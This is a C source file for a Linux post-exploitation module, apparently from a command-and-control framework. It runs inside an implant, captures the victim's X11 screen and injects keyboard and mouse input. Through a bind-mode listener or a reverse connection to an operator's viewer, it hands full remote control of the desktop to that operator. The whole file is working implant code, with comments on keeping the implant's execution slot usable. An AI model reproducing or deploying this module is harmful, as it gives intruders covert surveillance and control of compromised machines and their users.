/* vnc_linux.c — Linux (ELF) backend for the RFB/VNC server BOF.
 *
 * Screen capture and input injection go through X11 (libX11) and XTest
 * (libXtst). Those libraries are NOT loaded inside the rascal, so we resolve
 * them at runtime with dlopen/dlsym rather than as link-time externals (which
 * the loader could not satisfy). libc symbols (sockets, malloc, dl*) resolve
 * via dlsym(RTLD_DEFAULT) in the loader.
 *
 * Build (see build.sh): zig cc -target x86_64-linux-gnu -c -fno-pic ...
 */
#include "rfb.h"

/* ---- libc externs (resolved by the loader via dlsym(RTLD_DEFAULT)) ------- */
extern int    socket(int, int, int);
extern int    connect(int, const void *, unsigned int);
extern int    bind(int, const void *, unsigned int);
extern int    listen(int, int);
extern int    accept(int, void *, unsigned int *);
extern int    setsockopt(int, int, int, const void *, unsigned int);
extern long   recv(int, void *, unsigned long, int);
extern long   send(int, const void *, unsigned long, int);
extern int    close(int);
extern void  *malloc(unsigned long);
extern void   free(void *);
extern void  *dlopen(const char *, int);
extern void  *dlsym(void *, const char *);

#define AF_INET       2
#define SOCK_STREAM   1
#define SOL_SOCKET    1
#define SO_REUSEADDR  2
#define SO_RCVTIMEO   20
#define RTLD_NOW      2

/* Default seconds to wait for a viewer in bind mode. Bounded on purpose: this
   BOF holds the implant's single BOF execution slot for as long as it runs, so
   an unbounded accept() means no other BOF can run on that host again. See
   pkg/bof/inflight.go. */
#define BIND_WAIT_DEFAULT 120

/* struct timeval, hand-built like struct sin below. Both fields are 64-bit on
   the LP64 targets this object is built for (x86_64, aarch64). */
struct tval { long sec; long usec; };

/* sockaddr_in, hand-built to avoid header dependencies. */
struct sin {
    unsigned short family;
    unsigned short port;    /* network byte order */
    unsigned int   addr;    /* network byte order */
    unsigned char  zero[8];
};

static unsigned short hton16(unsigned short v) {
    return (unsigned short)((v << 8) | (v >> 8));
}

/* Parse dotted-quad IPv4 into network-order u32. Returns 0 on success. */
static int parse_ipv4(const char *s, unsigned int *out) {
    unsigned int parts[4], i = 0, cur = 0, digits = 0;
    for (; *s; s++) {
        if (*s >= '0' && *s <= '9') {
            cur = cur * 10 + (unsigned)(*s - '0');
            digits++;
            if (cur > 255) return -1;
        } else if (*s == '.') {
            if (!digits || i >= 3) return -1;
            parts[i++] = cur; cur = 0; digits = 0;
        } else {
            return -1;
        }
    }
    if (!digits || i != 3) return -1;
    parts[3] = cur;
    *out = (parts[0]) | (parts[1] << 8) | (parts[2] << 16) | (parts[3] << 24);
    return 0;
}

/* ---- X11 backend state --------------------------------------------------- */

typedef struct {
    int   width, height;
    int   xoffset, format;
    char *data;
    int   byte_order, bitmap_unit, bitmap_bit_order, bitmap_pad, depth;
    int   bytes_per_line, bits_per_pixel;
    unsigned long red_mask, green_mask, blue_mask;
} XImage_min;

typedef struct {
    int   sock;
    void *dpy;              /* Display*    */
    unsigned long root;     /* Window      */
    int   screen;
    int   w, h;
    int   prev_mask;
    /* libX11 */
    void *(*XOpenDisplay)(const char *);
    unsigned long (*XDefaultRootWindow)(void *);
    int   (*XDefaultScreen)(void *);
    int   (*XDisplayWidth)(void *, int);
    int   (*XDisplayHeight)(void *, int);
    XImage_min *(*XGetImage)(void *, unsigned long, int, int,
                             unsigned int, unsigned int, unsigned long, int);
    int   (*XDestroyImage)(XImage_min *);
    unsigned char (*XKeysymToKeycode)(void *, unsigned long);
    int   (*XFlush)(void *);
    /* libXtst */
    int   (*XTestFakeKeyEvent)(void *, unsigned int, int, unsigned long);
    int   (*XTestFakeButtonEvent)(void *, unsigned int, int, unsigned long);
    int   (*XTestFakeMotionEvent)(void *, int, int, int, unsigned long);
} xstate;

/* Derive shift/max from an X visual colour mask. */
static void mask_info(unsigned long mask, int *shift, unsigned int *max) {
    int s = 0;
    unsigned long m = mask;
    if (!m) { *shift = 0; *max = 0; return; }
    while (!(m & 1)) { m >>= 1; s++; }
    *shift = s;
    *max = (unsigned int)m;   /* number of bits set as a max value */
}

static int xs_get_size(void *ctx, int *w, int *h) {
    xstate *x = (xstate *)ctx;
    *w = x->w; *h = x->h;
    return (x->w > 0 && x->h > 0) ? 0 : -1;
}

static int xs_capture(void *ctx, unsigned char *bgra, int w, int h) {
    xstate *x = (xstate *)ctx;
    XImage_min *img = x->XGetImage(x->dpy, x->root, 0, 0,
                                   (unsigned int)w, (unsigned int)h,
                                   ~0UL, 2 /* ZPixmap */);
    int y, px;
    int rs, gs, bs; unsigned int rm, gm, bm;
    if (!img || !img->data) { if (img) x->XDestroyImage(img); return -1; }
    mask_info(img->red_mask, &rs, &rm);
    mask_info(img->green_mask, &gs, &gm);
    mask_info(img->blue_mask, &bs, &bm);
    if (!rm) { rm = 255; rs = 16; }
    if (!gm) { gm = 255; gs = 8; }
    if (!bm) { bm = 255; bs = 0; }
    for (y = 0; y < h; y++) {
        unsigned char *srow = (unsigned char *)img->data + (long)y * img->bytes_per_line;
        unsigned char *drow = bgra + (long)y * w * 4;
        for (px = 0; px < w; px++) {
            unsigned int pix;
            unsigned int r, g, b;
            if (img->bits_per_pixel == 32)
                pix = *(unsigned int *)(srow + px * 4);
            else if (img->bits_per_pixel == 16)
                pix = *(unsigned short *)(srow + px * 2);
            else if (img->bits_per_pixel == 24) {
                unsigned char *p = srow + px * 3;
                pix = (unsigned int)p[0] | ((unsigned int)p[1] << 8) | ((unsigned int)p[2] << 16);
            } else { pix = 0; }
            r = ((pix >> rs) & rm) * 255u / (rm ? rm : 255u);
            g = ((pix >> gs) & gm) * 255u / (gm ? gm : 255u);
            b = ((pix >> bs) & bm) * 255u / (bm ? bm : 255u);
            drow[px * 4 + 0] = (unsigned char)b;
            drow[px * 4 + 1] = (unsigned char)g;
            drow[px * 4 + 2] = (unsigned char)r;
            drow[px * 4 + 3] = 255;
        }
    }
    x->XDestroyImage(img);
    return 0;
}

static void xs_key(void *ctx, int down, unsigned int keysym) {
    xstate *x = (xstate *)ctx;
    unsigned char kc;
    if (!x->XTestFakeKeyEvent) return;
    kc = x->XKeysymToKeycode(x->dpy, (unsigned long)keysym);
    if (!kc) return;
    x->XTestFakeKeyEvent(x->dpy, kc, down ? 1 : 0, 0);
    x->XFlush(x->dpy);
}

static void xs_pointer(void *ctx, int mask, int px, int py) {
    xstate *x = (xstate *)ctx;
    int i;
    if (!x->XTestFakeMotionEvent) return;
    x->XTestFakeMotionEvent(x->dpy, x->screen, px, py, 0);
    /* Emit button transitions for buttons 1..5 (RFB bits 0..4). */
    for (i = 0; i < 5; i++) {
        int now = (mask >> i) & 1;
        int was = (x->prev_mask >> i) & 1;
        if (now != was)
            x->XTestFakeButtonEvent(x->dpy, (unsigned int)(i + 1), now, 0);
    }
    x->prev_mask = mask;
    x->XFlush(x->dpy);
}

static int  xs_recv(void *ctx, void *buf, int len) {
    return (int)recv(((xstate *)ctx)->sock, buf, (unsigned long)len, 0);
}
static int  xs_send(void *ctx, const void *buf, int len) {
    return (int)send(((xstate *)ctx)->sock, buf, (unsigned long)len, 0);
}
static void *xs_alloc(void *ctx, unsigned long sz) { (void)ctx; return malloc(sz); }
static void  xs_freem(void *ctx, void *p) { (void)ctx; free(p); }

/* Resolve X11/XTest entry points; returns 0 on success. */
static int x_load(xstate *x) {
    void *lx = dlopen("libX11.so.6", RTLD_NOW);
    void *lt = dlopen("libXtst.so.6", RTLD_NOW);
    if (!lx) lx = dlopen("libX11.so", RTLD_NOW);
    if (!lx) return -1;
    x->XOpenDisplay       = (void *(*)(const char *))dlsym(lx, "XOpenDisplay");
    x->XDefaultRootWindow = (unsigned long (*)(void *))dlsym(lx, "XDefaultRootWindow");
    x->XDefaultScreen     = (int (*)(void *))dlsym(lx, "XDefaultScreen");
    x->XDisplayWidth      = (int (*)(void *, int))dlsym(lx, "XDisplayWidth");
    x->XDisplayHeight     = (int (*)(void *, int))dlsym(lx, "XDisplayHeight");
    x->XGetImage          = (XImage_min *(*)(void *, unsigned long, int, int,
                              unsigned int, unsigned int, unsigned long, int))dlsym(lx, "XGetImage");
    x->XDestroyImage      = (int (*)(XImage_min *))dlsym(lx, "XDestroyImage");
    x->XKeysymToKeycode   = (unsigned char (*)(void *, unsigned long))dlsym(lx, "XKeysymToKeycode");
    x->XFlush             = (int (*)(void *))dlsym(lx, "XFlush");
    if (lt) {
        x->XTestFakeKeyEvent    = (int (*)(void *, unsigned int, int, unsigned long))dlsym(lt, "XTestFakeKeyEvent");
        x->XTestFakeButtonEvent = (int (*)(void *, unsigned int, int, unsigned long))dlsym(lt, "XTestFakeButtonEvent");
        x->XTestFakeMotionEvent = (int (*)(void *, int, int, int, unsigned long))dlsym(lt, "XTestFakeMotionEvent");
    }
    if (!x->XOpenDisplay || !x->XGetImage || !x->XDestroyImage) return -1;
    return 0;
}

/* ---- BOF entry ----------------------------------------------------------- */

void go(char *args, int len) {
    datap parser;
    char *mode, *host, *ports, *waits;
    int port, r, waitsec;
    xstate xs;
    rfb_ops ops;
    struct sin sa;
    int fd, connfd = -1;

    b_memset(&xs, 0, sizeof(xs));

    BeaconDataParse(&parser, args, len);
    mode  = BeaconDataExtract(&parser, 0);
    host  = BeaconDataExtract(&parser, 0);
    ports = BeaconDataExtract(&parser, 0);
    /* Optional 4th argument: seconds to wait for a viewer in bind mode. Older
       callers pack three, and BeaconDataExtract returns NULL past the end, so
       they keep working and get the default. */
    waits = BeaconDataExtract(&parser, 0);
    port  = b_atoi(ports);
    waitsec = waits ? b_atoi(waits) : 0;
    if (waitsec <= 0 || waitsec > 3600) waitsec = BIND_WAIT_DEFAULT;
    if (!mode) mode = "connect";
    if (!host || !*host) host = "127.0.0.1";
    if (port <= 0 || port > 65535) port = 5500;

    if (x_load(&xs) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "vncserver: X11 unavailable (no display / libX11)");
        return;
    }
    xs.dpy = xs.XOpenDisplay(0);
    if (!xs.dpy) {
        BeaconPrintf(CALLBACK_ERROR, "vncserver: XOpenDisplay(NULL) failed — no accessible X display");
        return;
    }
    xs.screen = xs.XDefaultScreen(xs.dpy);
    xs.root   = xs.XDefaultRootWindow(xs.dpy);
    xs.w      = xs.XDisplayWidth(xs.dpy, xs.screen);
    xs.h      = xs.XDisplayHeight(xs.dpy, xs.screen);

    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) { BeaconPrintf(CALLBACK_ERROR, "vncserver: socket() failed"); return; }

    b_memset(&sa, 0, sizeof(sa));
    sa.family = AF_INET;
    sa.port   = hton16((unsigned short)port);

    if (mode[0] == 'b') {           /* bind: listen for a viewer */
        int one = 1;
        struct tval tv;
        setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
        if (parse_ipv4(host, &sa.addr) != 0) sa.addr = 0; /* 0.0.0.0 */
        if (bind(fd, &sa, sizeof(sa)) != 0 || listen(fd, 1) != 0) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: bind/listen on :%d failed", port);
            close(fd); return;
        }
        /* accept() honours SO_RCVTIMEO on Linux, which is the whole point: an
           unbounded accept() parked this BOF — and with it the implant's only
           BOF slot — forever. Measured before this bound existed: one bind-mode
           VNC BOF left every later BOF on that rascal hanging with no output and
           no error for twenty minutes. */
        tv.sec = waitsec; tv.usec = 0;
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        BeaconPrintf(CALLBACK_OUTPUT, "vncserver: listening on %s:%d (%dx%d), %ds for a viewer",
                     host, port, xs.w, xs.h, waitsec);
        connfd = accept(fd, 0, 0);
        close(fd);
        if (connfd < 0) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: no viewer connected within %ds — "
                         "giving up so other BOFs can run on this host", waitsec);
            return;
        }
    } else {                        /* connect: reverse to vncviewer -listen */
        if (parse_ipv4(host, &sa.addr) != 0) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: bad IPv4 '%s' (reverse mode needs a dotted quad)", host);
            close(fd); return;
        }
        if (connect(fd, &sa, sizeof(sa)) != 0) {
            BeaconPrintf(CALLBACK_ERROR, "vncserver: connect to %s:%d failed", host, port);
            close(fd); return;
        }
        connfd = fd;
        BeaconPrintf(CALLBACK_OUTPUT, "vncserver: reverse-connected to %s:%d (%dx%d)", host, port, xs.w, xs.h);
    }

    if (connfd < 0) { BeaconPrintf(CALLBACK_ERROR, "vncserver: no client connection"); return; }

    ops.ctx = &xs;
    ops.get_size = xs_get_size;
    ops.capture  = xs_capture;
    ops.key      = xs_key;
    ops.pointer  = xs_pointer;
    ops.net_recv = xs_recv;
    ops.net_send = xs_send;
    ops.alloc    = xs_alloc;
    ops.freem    = xs_freem;
    ops.logf     = 0;
    xs.sock      = connfd;

    r = rfb_serve(&ops);
    close(connfd);
    if (r >= 0)
        BeaconPrintf(CALLBACK_OUTPUT, "vncserver: session ended, %d frames served", r);
    else
        BeaconPrintf(CALLBACK_ERROR, "vncserver: session error %d", r);
}
